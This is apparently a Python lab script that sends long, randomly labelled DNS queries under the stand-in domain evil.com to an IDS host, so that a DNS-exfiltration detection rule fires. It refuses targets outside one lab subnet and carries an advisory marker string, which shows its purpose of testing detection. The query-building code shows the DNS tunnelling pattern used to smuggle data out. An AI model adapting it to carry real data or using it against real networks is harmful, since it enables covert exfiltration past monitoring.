#!/usr/bin/env python3
"""R9100 DNS Exfiltration (Long Query) - Kali lab ATTACK (isolated VMware lab only).
Target default: 192.168.126.1 (NIDs host). Stdlib-first. Refuses non-lab
targets. NIDs side observe-only.
Usage: python3 R9100_dns_exfil_long.py [--target IP] [--size N] [--count N]
"""
from __future__ import annotations

import argparse
import random
import socket
import sys

TARGET = "192.168.126.1"
SUBNET = "192.168.126."

# Positive stimulus for R9100 (LEN:20): the rule's regex is the advisory
# marker INFO:DNS_EXFIL_LONG, so at least one script payload must carry it
# for the regex-lab pin (tests/lab/test_kali_script_coverage.py).
PAYLOADS = [
    "INFO:DNS_EXFIL_LONG large-dns-query.evil.com",
    "INFO:DNS_EXFIL_LONG \\x90 tunnelling label a1b2c3d4e5f6g7h8",
]

# Default label sizes: a normal DNS query is well under 20 bytes of UDP
# payload; the canary and lab positive carry >= 20 so the LEN:20 predicate
# (R9100) can distinguish tunnelling-sized queries from ordinary lookups.
DEFAULT_SIZE = 40
DEFAULT_COUNT = 5


def run(target: str, size: int, count: int) -> None:
    rng = random.Random(9100)
    port = 53
    sent = 0
    for i in range(count):
        label = "".join(rng.choice("abcdefghijkmnopqrstuvwxyz023456789") for _ in range(size - len(".evil.com")))
        query = f"{label}.evil.com"
        payload = f"\x00\x00\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00{chr(len(label))}{label}\x04evil\x03com\x00\x00\x01\x00\x01"
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(2.0)
            s.sendto(payload.encode("latin-1"), (target, port))
            sent += 1
        print(f"R9100 query {i + 1}/{count}: {len(payload)}B {query}", flush=True)
    print(f"R9100 sent {sent} long DNS payloads to {target}:{port}", flush=True)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--target", default=TARGET)
    ap.add_argument("--size", type=int, default=DEFAULT_SIZE)
    ap.add_argument("--count", type=int, default=DEFAULT_COUNT)
    args = ap.parse_args()
    if not args.target.startswith(SUBNET):
        print(f"REFUSE: {args.target} outside {SUBNET}0/24", file=sys.stderr)
        return 2
    run(args.target, args.size, args.count)
    return 0


if __name__ == "__main__":
    sys.exit(main())
